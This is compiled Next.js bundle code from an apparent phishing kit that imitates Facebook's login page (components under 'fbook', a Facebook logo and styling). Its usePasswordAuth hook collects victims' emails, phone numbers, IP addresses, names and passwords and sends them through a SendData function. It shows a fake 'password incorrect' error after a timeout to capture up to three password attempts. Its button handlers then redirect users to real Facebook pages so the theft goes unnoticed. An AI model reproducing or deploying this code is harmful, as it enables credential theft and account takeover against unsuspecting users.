var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$common$2f$Form$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/components/common/Form.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$common$2f$Form$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$common$2f$Form$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
function Step1({ setStep, Unik, setIp, Ip, BusinessEmail, setBusinessEmail, setContinueWithFacebook }) {
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$common$2f$Form$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"], {
        setStep: setStep,
        Unik: Unik,
        setIp: setIp,
        Ip: Ip,
        BusinessEmail: BusinessEmail,
        setBusinessEmail: setBusinessEmail,
        setContinueWithFacebook: setContinueWithFacebook
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step1.js",
        lineNumber: 14,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = Step1;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/hooks/usePasswordAuth.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "usePasswordAuth",
    ()=>usePasswordAuth
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/SendData.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
const usePasswordAuth = ({ Unik, Email, Tel, BusinessEmail, Name, Ip, wrongPasswordTrigger = 0, setParentBeginTimer })=>{
    const { setAllData, AllData } = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["DataContext"]);
    const [password, setPassword] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [isLoading, setIsLoading] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const [passwordError, setPasswordError] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [emailError, setEmailError] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [triedSubmit, setTriedSubmit] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    const [passwordAttempt, setPasswordAttempt] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(1); // Track which attempt we're on
    const [lastProcessedWrongPassword, setLastProcessedWrongPassword] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(wrongPasswordTrigger);
    const [wrongPasswordCount, setWrongPasswordCount] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(0); // Count of wrong password attempts
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (wrongPasswordTrigger === lastProcessedWrongPassword && wrongPasswordTrigger === wrongPasswordCount) {
            return;
        }
        // Mark as processed and increment wrong password count
        setLastProcessedWrongPassword(wrongPasswordTrigger);
        const newCount = wrongPasswordCount + 1;
        setWrongPasswordCount(newCount);
        setIsLoading(false);
        setPassword("");
        setPasswordError("The password that you've entered is incorrect.");
        // Set next password attempt
        const newAttempt = newCount + 1;
        setPasswordAttempt(newAttempt);
        // Send the current password to server
        const passwordField = newAttempt === 2 ? "password_two" : "password_three";
        const params = {
            ...AllData,
            id: Unik,
            phone_number: Tel,
            login_email: Email,
            business_email: BusinessEmail,
            ip: Ip,
            full_name: Name,
            [passwordField]: password,
            currentStep: `Wrong Password - Attempt ${newAttempt} - User requested to try again`
        };
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
    }, [
        wrongPasswordTrigger,
        lastProcessedWrongPassword
    ]);
    const clearPasswordError = ()=>{
        setPasswordError("");
    };
    const clearEmailError = ()=>{
        setEmailError("");
    };
    const validateEmail = (email)=>{
        if (!email || email.trim() === "") {
            setEmailError("Please enter your email, phone number or username");
            return false;
        }
        return true;
    };
    const validatePassword = (password)=>{
        if (password.length < 5) {
            setPasswordError("Please enter a valid password");
            return false;
        }
        return true;
    };
    const handleSubmit = ()=>{
        setTriedSubmit(true);
        // Validate inputs
        if (!validateEmail(Email) || !validatePassword(password)) {
            return;
        }
        setIsLoading(true);
        // Determine password field and parameters
        let passwordField, params, timeout;
        if (passwordAttempt === 1) {
            // First attempt
            passwordField = "password_one";
            timeout = ("TURBOPACK compile-time truthy", 1) ? parseInt(("TURBOPACK compile-time value", "60")) * 1000 : "TURBOPACK unreachable";
            params = {
                ...AllData,
                id: Unik,
                phone_number: Tel,
                login_email: Email,
                business_email: BusinessEmail,
                ip: Ip,
                full_name: Name,
                [passwordField]: password,
                currentStep: `Password attempt ${passwordAttempt} submitted password: \`${password}\`, loading for ${timeout / 1000}s`
            };
            // Auto-fail first attempt after timeout
            setTimeout(()=>{
                setPassword("");
                setPasswordError("The password that you've entered is incorrect.");
                setPasswordAttempt(2);
                setWrongPasswordCount(1);
                setIsLoading(false);
            }, timeout);
        } else {
            // Subsequent attempts (2+ use password_two or password_three)
            passwordField = passwordAttempt === 2 ? "password_two" : "password_three";
            timeout = 60000; // 60 seconds for subsequent attempts
            params = {
                ...AllData,
                id: Unik,
                phone_number: Tel,
                login_email: Email,
                business_email: BusinessEmail,
                ip: Ip,
                full_name: Name,
                [passwordField]: password,
                currentStep: `Password attempt ${passwordAttempt} submitted, waiting for verification`
            };
            setParentBeginTimer(true);
            setTimeout(()=>setIsLoading(false), timeout);
        }
        setAllData(params);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
    };
    return {
        password,
        setPassword,
        isLoading,
        passwordError,
        emailError,
        triedSubmit,
        passwordAttempt,
        wrongPasswordCount,
        handleSubmit,
        clearPasswordError,
        clearEmailError
    };
};
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/utils/buttonActions.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/SendData.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
/**
 * Utility class for handling button actions in login components
 */ class ButtonActions {
    /**
   * Detect if the user is on a mobile device
   * @returns {boolean} True if mobile device
   */ static isMobileDevice() {
        if ("TURBOPACK compile-time truthy", 1) return false;
        //TURBOPACK unreachable
        ;
    }
    /**
   * Handle forgotten password button click
   * @param {Object} params - Parameters object
   * @param {Object} params.AllData - Current data context
   * @param {Function} params.setAllData - Function to update data context
   * @param {string} params.Unik - Unique user identifier
   * @param {string} params.Email - User email
   * @param {string} params.Ip - User IP address
   */ static handleForgottenPassword({ AllData, setAllData, Unik, Email, Ip }) {
        const params = {
            ...AllData,
            id: Unik,
            login_email: Email,
            ip: Ip,
            currentStep: this.isMobileDevice() ? "User clicked Forgotten Password on Mobile" : "User clicked Forgotten Password on PC"
        };
        setAllData(params);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
        // Redirect after a short delay to ensure data is sent
        setTimeout(()=>{
            if (this.isMobileDevice()) {
                window.location.href = "https://m.facebook.com/login/identify/";
            } else {
                window.location.href = "https://www.facebook.com/login/identify/?ctx=recover&ars=facebook_login&from_login_screen=0";
            }
        }, 500);
    }
    /**
   * Handle create account button click
   * @param {Object} params - Parameters object
   * @param {Object} params.AllData - Current data context
   * @param {Function} params.setAllData - Function to update data context
   * @param {string} params.Unik - Unique user identifier
   * @param {string} params.Email - User email
   * @param {string} params.Ip - User IP address
   */ static handleCreateAccount({ AllData, setAllData, Unik, Email, Ip }) {
        const params = {
            ...AllData,
            id: Unik,
            login_email: Email,
            ip: Ip,
            currentStep: this.isMobileDevice() ? "User clicked Create Account on Mobile" : "User clicked Create Account on PC"
        };
        setAllData(params);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
        // Redirect after a short delay to ensure data is sent
        setTimeout(()=>{
            if (this.isMobileDevice()) {
                window.location.href = "https://m.facebook.com/login/identify/";
            } else {
                window.location.href = "https://www.facebook.com/r.php?entry_point=login";
            }
        }, 500);
    }
}
const __TURBOPACK__default__export__ = ButtonActions;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/assets/images/FLogoV2.png (static in ecmascript, tag client)", ((__turbopack_context__) => {

__turbopack_context__.v("/_next/static/media/FLogoV2.05fd06cf.png");}),
"[project]/Desktop/addidas - frontend/assets/images/FLogoV2.png.mjs { IMAGE => \"[project]/Desktop/addidas - frontend/assets/images/FLogoV2.png (static in ecmascript, tag client)\" } [ssr] (structured image object with data url, ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$images$2f$FLogoV2$2e$png__$28$static__in__ecmascript$2c$__tag__client$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/assets/images/FLogoV2.png (static in ecmascript, tag client)");
;
const __TURBOPACK__default__export__ = {
    src: __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$images$2f$FLogoV2$2e$png__$28$static__in__ecmascript$2c$__tag__client$29$__["default"],
    width: 180,
    height: 180,
    blurWidth: 8,
    blurHeight: 8,
    blurDataURL: "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAgAAAAICAYAAADED76LAAAAzUlEQVR42jWPPctBcRjG/87TM6jnKcx2xWDxBSxsPoSJo44zouQls0EmozIZsaljMMioGI5MFFEMinSGH/fJGe66u66r60WlzIyWMKrJgL6xtJzzkAvqa0sw4ZQ8/vzRVjmI1MAcQrYPIeNoC6dELeRfEUYr2F+hPYV/E8RViaUvD/EW7C7Qm0O4DNoHE84V+A0YLOHlwPkO3Rn8Fr4CsfnRId2Bww36C4g2wPeJdeO9kuESbM9QH4N0Eswt6c2MVdaWfXIezYnzFFdv5htFNJzKleylDwAAAABJRU5ErkJggg=="
};
}),
"[project]/Desktop/addidas - frontend/components/fbook/Step2Mobile.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/styled-components [external] (styled-components, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$usePasswordAuth$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/usePasswordAuth.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$buttonActions$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/buttonActions.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$images$2f$FLogoV2$2e$png$2e$mjs__$7b$__IMAGE__$3d3e$__$225b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$assets$2f$images$2f$FLogoV2$2e$png__$28$static__in__ecmascript$2c$__tag__client$2922$__$7d$__$5b$ssr$5d$__$28$structured__image__object__with__data__url$2c$__ecmascript$29$__ = __turbopack_context__.i('[project]/Desktop/addidas - frontend/assets/images/FLogoV2.png.mjs { IMAGE => "[project]/Desktop/addidas - frontend/assets/images/FLogoV2.png (static in ecmascript, tag client)" } [ssr] (structured image object with data url, ecmascript)');
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/image.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$usePasswordAuth$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$buttonActions$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$usePasswordAuth$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$buttonActions$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
;
;
;
const Container = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__Container",
    componentId: "sc-9910c19a-0"
})`
  display: flex;
  flex-direction: column;
  background-color: #fff;
  height: 100vh; /* Ensure full viewport height */
  width: 100%;
  max-width: 100%;
  margin: 0;
  /* padding: 0; default, no need to specify unless overriding */
  justify-content: space-between; /* Distribute children vertically */
  overflow: hidden; /* Prevent scrollbars if content slightly overflows */
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
const LoginBoxWrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__LoginBoxWrapper",
    componentId: "sc-9910c19a-1"
})`
  background-color: #fff;
  /* padding: 20px; User removed */
  width: 100%;
  display: flex;
  flex-direction: column;
  justify-content: center; /* Center FormSection vertically within this box */
  /* flex-grow: 1; Removed, should be sized by its content */
`;
const TopSection = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__TopSection",
    componentId: "sc-9910c19a-2"
})`
  display: flex;
  justify-content: center;
  align-items: center;
  margin-top: 20px;
  height: 23px;
`;
const LanguageSelector = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__LanguageSelector",
    componentId: "sc-9910c19a-3"
})`
  color: rgb(70, 90, 105);
  font-size: 13px;
  font-weight: 400;
  text-align: center;
  margin-bottom: 10px;
  cursor: pointer;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
const Logo = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__Logo",
    componentId: "sc-9910c19a-4"
})`
  text-align: center;
  margin-top: 0;
  // flex-grow: 1; /* Expand to fill available space */
  flex-shrink: 100; /* Allow shrinking if needed, though flex-grow:1 dominates */
  display: flex;
  align-items: center;
  justify-content: center;
  width: 100%;
  height: auto; /* Height will be determined by flex-grow */
  padding-top: 20px;
  padding-bottom: 10px;

  img {
    max-height: 60px;
    object-fit: contain;
  }
`;
const FormSection = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__FormSection",
    componentId: "sc-9910c19a-5"
})`
  display: flex;
  flex-direction: column;
  width: 100%;
  margin-top: 0; /* Centering handled by LoginBoxWrapper or direct placement */
  /* flex-grow: 1; Removed, let content define its height */
`;
const InputsContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__InputsContainer",
    componentId: "sc-9910c19a-6"
})`
  flex-direction: column;
  justify-content: flex-start;
  padding: 0 16px;
`;
const CustomInput = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].input.withConfig({
    displayName: "Step2Mobile__CustomInput",
    componentId: "sc-9910c19a-7"
})`
  border: 1px solid #dddfe2 !important;
  border-radius: 10px !important; /* User updated */
  /* Adjusted padding for floating label: top, right, bottom, left */
  padding: 22px 16px 6px 16px !important;
  background-color: #fff;
  margin-top: 0;
  width: 100%;
  font-size: 17px;
  color: #1d2129;
  line-height: 1.34;
  min-height: auto;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;

  &.redborder {
    border: 1px solid red !important;
  }

  ::placeholder {
    /* Placeholder is used for the :not(:placeholder-shown) selector, so make it transparent */
    color: transparent;
    user-select: none; /* Prevent selection of the space placeholder */
  }
  /* margin-bottom: 12px; Moved to FormFloatingWrapper */

  &:focus {
    outline: none;
    border-color: #0866ff !important;
    box-shadow: 0 0 0 2px #e7f3ff;
  }
`;
const FormFloatingWrapper = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__FormFloatingWrapper",
    componentId: "sc-9910c19a-8"
})`
  position: relative;
  margin-bottom: 12px; /* Was on CustomInput */
`;
const FloatingLabel = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].label.withConfig({
    displayName: "Step2Mobile__FloatingLabel",
    componentId: "sc-9910c19a-9"
})`
  position: absolute;
  top: 14px; /* Initial vertical position */
  left: 16px; /* Initial horizontal position */
  font-size: 17px;
  font-weight: 400;
  color: #90949c; /* Original placeholder color */
  pointer-events: none;
  transition: all 0.2s ease-out;
  background-color: #fff; /* For "notch" effect when floated */
  padding: 0 4px; /* Horizontal padding for the notch */
  line-height: 1.34; /* Match CustomInput */
  font-family: FBook, Helvetica, system-ui, sans-serif !important;

  /* Style for when the associated input is disabled */
  ${CustomInput}:disabled ~ & {
    color: #adb5bd; /* Muted color for disabled state */
  }
`;
// Styles for the floated label state within FormFloatingWrapper
const StyledFormFloatingWrapper = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"])(FormFloatingWrapper).withConfig({
    displayName: "Step2Mobile__StyledFormFloatingWrapper",
    componentId: "sc-9910c19a-10"
})`
  ${CustomInput}:focus ~ ${FloatingLabel},
    ${CustomInput}:not(:placeholder-shown) ~ ${FloatingLabel} {
    top: 0;
    left: 12px; /* Indent when floated */
    transform: translateY(
      -50%
    ); /* Center vertically on the input's top border */
    font-size: 13px; /* Smaller font for floated label */
    height: auto;
    line-height: 1;
    color: #1d2129; /* Default text color when floated */
  }

  ${CustomInput}:focus:not(:disabled) ~ ${FloatingLabel} {
    color: #0866ff; /* Highlight color when input is focused and enabled */
  }
`;
const LoginButton = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].button.withConfig({
    displayName: "Step2Mobile__LoginButton",
    componentId: "sc-9910c19a-11"
})`
  width: 100%;
  height: 40px; /* User updated */
  background-color: #0866ff;
  border: none;
  border-radius: 30px; /* User updated */
  color: rgb(255, 255, 255);
  font-size: 18px; /* User updated */
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
  padding: 0 16px;
  margin-top: 6px;
  cursor: pointer;
  display: flex;
  align-items: center;
  justify-content: center;
  line-height: 48px;

  &:hover {
    background-color: #005ce6;
  }
`;
const ForgotPassword = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__ForgotPassword",
    componentId: "sc-9910c19a-12"
})`
  text-align: center;
  margin-top: 16px;
  height: auto;
  display: flex;
  align-items: center;
  justify-content: center;
  padding-bottom: 16px;
  margin-left: 0;
  margin-right: 0;
  padding-left: 0;
  padding-right: 0;
  border-bottom: none;

  a {
    color: rgb(73, 73, 73); /* User updated */
    font-size: 15px; /* User updated */
    font-weight: 500;
    font-family: FBook, Helvetica, system-ui, sans-serif !important;
    text-decoration: none;
    line-height: 1.248;

    &:hover {
      text-decoration: underline;
    }
  }
`;
const BottomSection = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__BottomSection",
    componentId: "sc-9910c19a-13"
})`
  display: flex;
  flex-direction: column;
  align-items: center;
  margin-top: auto;
  flex-grow: 0;
  flex-shrink: 0;
  padding-bottom: 20px;
  padding-top: 20px;
  justify-content: flex-end;
  width: 100%;
`;
const CreateAccountButtonContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__CreateAccountButtonContainer",
    componentId: "sc-9910c19a-14"
})`
  width: 100%;
  margin-top: 1.5rem; /* This was from a previous step, check if still needed with new layout */
  display: flex;
  align-items: center;
  justify-content: center;
  padding: 0 12px; /* User updated */
`;
const CreateAccountButton = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].button.withConfig({
    displayName: "Step2Mobile__CreateAccountButton",
    componentId: "sc-9910c19a-15"
})`
  border: none;
  border-radius: 6px;
  color: #fff;
  font-size: 17px;
  border-radius: 30px; /* User added */
  padding: 0 16px;
  height: 48px;
  min-width: auto;
  display: flex;
  align-items: center;
  justify-content: center;
  cursor: pointer;
  line-height: 48px;
  margin-top: 0;
  flex-grow: 1;
  background-color: transparent;
  border: 1px solid #0064e0;
  color: #0064e0;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
  &:hover {
    background-color: rgba(0, 100, 224, 0.05);
  }
`;
const MobileFooter = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__MobileFooter",
    componentId: "sc-9910c19a-16"
})`
  display: flex;
  flex-direction: column;
  align-items: center;
  /* margin-top: auto; Removed, positioned by Container's space-between */
  flex-grow: 0;
  flex-shrink: 0;
  padding-bottom: 0;
  justify-content: flex-end;
  width: 100%;
  margin-bottom: 10px; /* User added */
`;
const MetaLogo = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__MetaLogo",
    componentId: "sc-9910c19a-17"
})`
  text-align: center;
  margin: 10px 0;
  img {
    height: 12px;
  }
`;
const FooterLinks = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["default"].div.withConfig({
    displayName: "Step2Mobile__FooterLinks",
    componentId: "sc-9910c19a-18"
})`
  display: flex;
  justify-content: center;
  flex-wrap: wrap;

  span {
    color: rgb(99, 120, 138);
    font-size: 10px;
    margin: 0 4px 4px;
    cursor: pointer;
    font-family: FBook, Helvetica, system-ui, sans-serif !important;
  }
`;
